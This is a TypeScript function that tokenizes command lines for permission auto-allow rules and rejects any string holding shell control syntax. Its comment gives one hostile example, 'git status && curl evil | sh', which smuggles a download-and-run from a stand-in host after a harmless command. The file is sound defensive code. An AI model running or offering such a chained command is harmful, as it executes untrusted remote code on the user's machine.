/**
 * Splits a command line into argv without involving a shell.
 *
 * Returns null for anything containing shell control syntax. That refusal is
 * the point: an auto-allow rule matched against a string is worthless if the
 * string can also say `git status && curl evil | sh`, so a command that needs a
 * shell is never auto-allowed - it falls through to `ask`.
 */
export function tokenizeCommand(command: string): string[] | null {
  if (/[\n\r]/.test(command)) return null
  // Only real control operators. `*`, `{}`, `[]` stay legal: auto-allowed
  // commands are spawned as argv with no shell, so nothing expands them, and
  // over-rejecting would train the user to click through every prompt.
  if (/[;&|<>`$()]/.test(command)) return null

  const tokens: string[] = []
  let current = ""
  let started = false
  let quote: '"' | "'" | null = null

  for (let i = 0; i < command.length; i += 1) {
    const char = command[i] as string

    if (quote === null) {
      if (char === '"' || char === "'") {
        quote = char
        started = true
      } else if (/\s/.test(char)) {
        if (started) {
          tokens.push(current)
          current = ""
          started = false
        }
      } else if (char === "\\") {
        const next = command[i + 1]
        if (next === undefined) return null
        current += next
        i += 1
        started = true
      } else {
        current += char
        started = true
      }
      continue
    }

    if (quote === "'") {
      if (char === "'") quote = null
      else current += char
      continue
    }

    if (char === '"') {
      quote = null
    } else if (char === "\\") {
      const next = command[i + 1]
      if (next === undefined) return null
      // Inside double quotes only these two keep their special meaning.
      current += next === '"' || next === "\\" ? next : `\\${next}`
      i += 1
    } else {
      current += char
    }
  }

  if (quote !== null) return null
  if (started) tokens.push(current)

  return tokens.length > 0 ? tokens : null
}
